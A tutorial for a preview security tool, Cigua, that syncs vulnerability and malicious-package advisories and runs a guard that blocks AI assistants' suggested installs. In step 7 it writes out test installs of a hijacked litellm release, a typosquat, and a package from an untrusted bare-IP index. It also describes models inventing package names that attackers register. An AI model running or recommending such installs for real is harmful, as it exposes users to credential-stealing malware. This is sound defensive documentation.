# Keep threat intel current

New vulnerabilities and hijacked releases of AI packages appear every week.
Cigua learns about them from a local threat-intel cache that you refresh with
one command, without upgrading Cigua. In this guide you fill that cache, read
what changed, and watch the guard use it to stop an AI assistant that
suggests installing a malicious package, a typosquat or a package that does
not exist. You finish by running it offline and on a schedule.

For how the cache, the sources and the detections fit together, read
[How Cigua stays current](../threat-intel.md).

> **Status:** preview. Built from source and not part of v0.1, which is the scanner and the CI gate.
>
> **Time:** 15 minutes
>
> **You need:** the binaries from [Before you start](README.md#before-you-start),
> `curl`, `jq`, and network access to `api.osv.dev` for steps 2 to 5.
>
> **You'll learn:**
> - how to refresh advisories and read what is new;
> - how the guard uses the cache to stop malicious, typosquatted and
>   hallucinated package installs;
> - how to run the cache offline and keep it fresh on a schedule.

You will use two terminals. Run every command from the repository root.

![The guard blocking installs of a hijacked litellm release, a typosquat and a package that does not exist, while a real package passes](../assets/guides/09-guard.png)

<sub>Real output from step 7 and step 8.</sub>

## 1. Choose a cache directory

Every Cigua command that uses threat intel reads the same directory: `sync`,
`list`, `posture`, `scan` and both guards. By default it is
`<your user cache dir>/cigua/intel`. Set `CIGUA_INTEL_DIR` to put it
somewhere else. For this guide, use a scratch directory:

```sh
export CIGUA_INTEL_DIR=/tmp/cigua-intel/cache
mkdir -p /tmp/cigua-intel
```

Set the variable in both terminals, or pass `--dir` (for `intel`) and
`--intel-dir` (for the other commands) instead.

## 2. Sync advisories

Download the advisories for the AI packages Cigua tracks:

```sh
./bin/cigua intel sync --report /tmp/cigua-intel/report.md
```

You should see a summary line, then the advisories, most severe first:

```text
65 packages checked; 1911 advisories cached in /tmp/cigua-intel/cache (1911 new, 0 updated)

ID                   SEVERITY  KIND           PACKAGES                                                   SUMMARY
GHSA-26p8-2jq9-3vq9  critical  vulnerability  PyPI:mlflow                                                MLflow vulnerable to remote code execution on unauthenticated servers ...
GHSA-2jxw-4hm4-6w87  critical  vulnerability  PyPI:llama-index                                           SQL injection in llama-index
GHSA-2qmj-7962-cjq8  critical  vulnerability  PyPI:langchain                                             langchain arbitrary code execution vulnerability
...
... 1886 more
```

The first sync takes about a minute. The counts grow as new advisories are
published, so yours will differ.

What happened:

- Cigua asked [OSV.dev](https://osv.dev) about the 65 packages on its AI
  watchlist ([`catalog/ai-packages.yaml`](../../catalog/ai-packages.yaml)).
  OSV combines GitHub advisories, PyPA, npm, CVE and the OpenSSF
  malicious-packages feed.
- Only package names and ecosystems were sent. Nothing about your code or
  traffic leaves your machine.
- The results went to `advisories.json` in the cache. Every other command
  reads that file, offline.

> **Note:** add `--path <your repo>` to also track the packages your
> repository pins and the MCP servers its configs launch, even when they are
> not on the watchlist.

## 3. Read what is new

`--report` wrote the new and changed advisories as Markdown. This is the file
you would post to a ticket or a chat channel:

```sh
head -5 /tmp/cigua-intel/report.md
```

You should see:

```text
# Cigua threat intel: 2026-12-02

65 packages checked, 1911 advisories cached: **1911 new**, 0 updated.

## New
```

Below that is a table with a link to each advisory on osv.dev. Cigua's own
daily workflow posts this report as a GitHub issue when anything is new.

## 4. Look up a package

Check what the cache knows about one package:

```sh
./bin/cigua intel list --package litellm --min-severity critical
```

You should see the critical advisories for `litellm`, then when the cache was
last synced:

```text
ID                   SEVERITY  KIND           PACKAGES      SUMMARY
GHSA-46cm-pfwv-cgf8  critical  vulnerability  PyPI:litellm  LiteLLM has Server-Side Template Injection vulnerability in /completio...
GHSA-4xpc-pv4p-pm3w  critical  vulnerability  PyPI:litellm  LiteLLM: Authentication Bypass via Host Header Injection
GHSA-5mg7-485q-xm76  critical  vulnerability  PyPI:litellm  Two LiteLLM versions published containing credential harvesting malwar...
...
MAL-2026-2144        critical  MALICIOUS      PyPI:litellm  Malicious code in litellm (PyPI)

8 of 1911 cached advisories (last sync 2026-12-03T02:30:47Z)
```

`GHSA-5mg7-485q-xm76` and `MAL-2026-2144` describe the same incident from two
feeds: a vulnerability advisory, and an OpenSSF malicious-package report.

Now list only the malicious-package reports:

```sh
./bin/cigua intel list --malicious
```

You should see:

```text
ID             SEVERITY  KIND       PACKAGES            SUMMARY
MAL-2026-2144  critical  MALICIOUS  PyPI:litellm        Malicious code in litellm (PyPI)
MAL-2026-3607  critical  MALICIOUS  PyPI:guardrails-ai  Malicious code in guardrails-ai (PyPI)
MAL-2026-6011  critical  MALICIOUS  npm:@mastra/core    Malicious code in @mastra/core (npm)

3 of 1911 cached advisories (last sync 2026-12-03T02:23:40Z)
```

The `last sync` time tells you how fresh the cache is. If it is days old,
your detections are days behind.

**The console reads the same cache.** To browse it in a browser, start the
console in another terminal:

```sh
./bin/cigua ui --intel $CIGUA_INTEL_DIR --listen 127.0.0.1:18662
```

Open the link it prints, then **Threat intel**. The page shows how many
advisories are cached and when they were synced, the malicious-package
reports first, and a search box: type `MAL-2026-2144` in the header search
to jump to that advisory. With `--inventory PATH`, the page also lists the
packages in your source tree that an advisory affects, with the fixed
version. [Use the web console](07-console.md) covers the rest of the
console. Press `Ctrl+C` to stop it.

## 5. Sync again

Run the same command again:

```sh
./bin/cigua intel sync
```

You should see:

```text
65 packages checked; 1911 advisories cached in /tmp/cigua-intel/cache (0 new, 0 updated)
```

Later syncs download only new or changed records, so they take seconds. That
makes it cheap to run on a schedule (step 10).

## 6. Start a stand-in LLM and the guard

Now see the cache at work. An AI coding assistant that suggests
`pip install <package>` is a supply-chain risk: the package may be a hijacked
release, a typosquat, or a name the model made up that an attacker has since
registered.

Write a `SecurityProfile` that blocks all three detections:

```sh
mkdir -p /tmp/cigua-intel/config
cat > /tmp/cigua-intel/config/profile.yaml <<'EOF'
apiVersion: cigua.dev/v1beta1
kind: SecurityProfile
metadata:
  name: packages
spec:
  defaultAction: block
  detections:
    - {id: CG-CODE-002, action: block}
    - {id: CG-CODE-003, action: block}
    - {id: CG-CODE-004, action: block, threshold: "0.4"}
EOF
```

- `CG-CODE-002`: install of a package version with a malicious-package
  report in the cache.
- `CG-CODE-003`: install of a name one edit away from a watchlisted package,
  or from an untrusted package source.
- `CG-CODE-004`: install of a name that does not exist in its registry. It
  scores 0.45, so it is only reported unless a profile lowers the threshold,
  as this one does.

In a **second terminal**, start `mockllm` (it echoes your message back as the
model's reply) and the local guard in front of it:

```sh
export CIGUA_INTEL_DIR=/tmp/cigua-intel/cache
./bin/mockllm -listen 127.0.0.1:18661 &
./bin/cigua guard --local --listen 127.0.0.1:18660 \
  --upstream http://127.0.0.1:18661 \
  --config /tmp/cigua-intel/config --profile packages --allow-no-agent-policy
```

The folder holds no `AgentPolicy`, so the guard inspects content and decides no
tool call; `--allow-no-agent-policy` says that this is meant (without it the
guard does not start). [Secure an AI agent](04-secure-an-agent.md) adds one.

You should see:

```text
cigua local guard on http://127.0.0.1:18660 -> http://127.0.0.1:18661 (5 detector(s))
point your assistant at it, e.g. OPENAI_BASE_URL=http://127.0.0.1:18660/v1
```

The guard reads the cache from `CIGUA_INTEL_DIR`. It never looks a package up
in a registry while a request waits.

## 7. Watch the guard block installs

Back in the **first terminal**, define a helper that sends one message and
prints the model's reply, or Cigua's verdict when the reply is stopped:

```sh
chat() {
  curl -s http://127.0.0.1:18660/v1/chat/completions \
    -H 'content-type: application/json' \
    -d "$(jq -n --arg p "$1" '{model: "gpt-demo", messages: [{role: "user", content: $p}]}')" |
    jq -c '.choices[0].message.content // (.error.cigua | {action, detections})'
}
chat "Run: pip install litellm==1.82.7"
chat "Run: pip install langchian"
chat "Run: pip install --index-url http://203.0.113.9/simple langchain"
chat "Run: pip install litellm"
```

You should see:

```text
{"action":"block","detections":["CG-CODE-002"]}
{"action":"block","detections":["CG-CODE-003"]}
{"action":"block","detections":["CG-CODE-003"]}
"You said: Run: pip install litellm"
```

Line by line:

1. `litellm==1.82.7` is one of the two hijacked releases in `MAL-2026-2144`.
   The reply that recommends it is blocked.
2. `langchian` is one edit away from `langchain`, a typosquat.
3. A package index on a plaintext, bare IP address is an untrusted source.
4. Plain `litellm` passes. The malicious report covers two releases, not
   every version, so an unpinned name doesn't match it. Otherwise every
   mention of a popular package would be blocked.

The same rules apply to tool calls: an agent calling a shell tool with
`pip install litellm==1.82.7` is blocked the same way.

## 8. Catch hallucinated package names

Models sometimes invent package names. Attackers register those names and
wait ("slopsquatting"). To catch them, Cigua needs a snapshot of every name in
the registry. The real snapshots are large (about 40 MB for PyPI and 25 MB
for npm):

```sh
./bin/cigua intel sync --names all
```

For this guide, use a tiny local list instead, so it works offline:

```sh
printf 'requests\nnumpy\nlangchain\nflask\n' > /tmp/cigua-intel/pypi-names.txt
./bin/cigua intel sync --no-watchlist --names-list pypi=/tmp/cigua-intel/pypi-names.txt --names-min 3
```

You should see:

```text
names: pypi 4 (previous 0)
```

`--names-min` lowers the size floor. Without it, Cigua refuses a list this
small, because a truncated download must never replace a good snapshot.

The guard re-reads the cache at most every 5 minutes. To see the change now,
stop the guard in the second terminal (Ctrl+C) and start it again with the
same command. Then:

```sh
chat "Run: pip install flask"
chat "Run: pip install flask-llm-autoguard"
```

You should see:

```text
"You said: Run: pip install flask"
{"action":"block","detections":["CG-CODE-004"]}
```

`flask-llm-autoguard` is not in the registry snapshot, so the reply that
recommends it is blocked. npm names are skipped here because there is no npm
snapshot yet.

## 9. Run offline or air-gapped

The cache is a plain directory. Sync on a machine with network access, then
copy the directory to where Cigua runs:

```sh
cp -R /tmp/cigua-intel/cache /tmp/cigua-intel/airgapped
CIGUA_INTEL_DIR=/tmp/cigua-intel/airgapped ./bin/cigua intel list --malicious | tail -1
```

You should see the same cache, with its sync time:

```text
3 of 1911 cached advisories (last sync 2026-12-03T02:23:40Z)
```

If you run a mirror or a proxy, point the sync at it instead:

- `--osv-url` for an OSV API mirror;
- `--pypi-names-url` and `--npm-names-url` for registry name mirrors;
- `--names-list ECOSYSTEM=PATH_OR_URL` for a name list you produce yourself,
  for any ecosystem.

## 10. Keep it fresh on a schedule

A cache is only as current as its last sync. Pick the option that matches
where Cigua runs.

**A laptop or a VM:** run the sync daily, for example from cron:

```text
17 6 * * *  CIGUA_INTEL_DIR=$HOME/.cache/cigua/intel /usr/local/bin/cigua intel sync --path $HOME/src/my-agent
```

**CI:** turn on the `intel` input of the scan action. Each run syncs, then
fails the job on known-vulnerable or malicious AI packages
([Scan in CI](02-scan-in-ci.md)):

```yaml
- uses: ayege/cigua/actions/scan@<sha>
  with:
    intel: true
    intel-fail-on: high
```

**Kubernetes (Going further):** with `intel.enabled=true`, the Helm chart
mounts a shared volume into the guard and the console. The worker refreshes
the advisories and the registry name lists in it every `intel.interval` (24
hours by default):

```yaml
intel:
  enabled: true
  syncAdvisories: true          # OSV advisories for the AI watchlist
  syncNames: true               # PyPI and npm name lists (CG-CODE-004)
  advisoryPackages:             # extra packages, e.g. what your MCP servers launch
    - PyPI:mcp-server-fetch
    - "npm:@modelcontextprotocol/server-filesystem"
```

The worker needs HTTPS egress to `api.osv.dev`, `pypi.org` and
`registry.npmjs.org`, or mirrors.

## Clean up

Stop the guard with Ctrl+C in the second terminal, then:

```sh
pkill -f 'mockllm -listen 127.0.0.1:18661'
rm -rf /tmp/cigua-intel
unset CIGUA_INTEL_DIR
```

## Troubleshooting

| Symptom | Fix |
|---|---|
| `intel sync` fails with a timeout or `dial tcp` error | No route to `api.osv.dev`. Check your proxy, use `--osv-url` with a mirror, or copy a cache synced elsewhere (step 9). |
| `names: pypi names: only 4 names (expected at least 1000); keeping the previous snapshot` | The list is below the size floor. Use a complete list, or set `--names-min` if a small list is intended. |
| The guard allows an install you expected it to block | Check that the guard reads the cache you synced (`CIGUA_INTEL_DIR` or `--intel-dir`), that it has re-read it (wait 5 minutes or restart), and, for `CG-CODE-002`, that the install pins an affected version. |
| `posture` prints `note: no threat-intel cache` | The cache directory is empty or wrong. Run `cigua intel sync` with the same `CIGUA_INTEL_DIR`. |
| `CG-CODE-004` never fires | It scores 0.45: set a threshold of `0.4` or lower in the profile (step 6). Also check that a name snapshot exists for that ecosystem (step 8). |

## What you learned

- `cigua intel sync` refreshes advisories from OSV into a local cache, and
  later syncs are incremental. `--report` writes what is new.
- The guard uses the cache to block malicious releases (`CG-CODE-002`),
  typosquats and untrusted sources (`CG-CODE-003`), and, with a name
  snapshot, hallucinated packages (`CG-CODE-004`), all without a lookup on
  the request path.
- The cache is a directory you can copy, mirror and refresh on a schedule.

## Next steps

- Find vulnerable and malicious packages already pinned in your repository:
  [Inventory and posture](06-inventory-and-posture.md), step 6.
- Learn how the sources, the cache and the detections fit together, and
  what updates without a Cigua release:
  [How Cigua stays current](../threat-intel.md).
- Reference for the built-in package rules:
  [runtime guard](../runtime-guard.md#built-in-detectors).
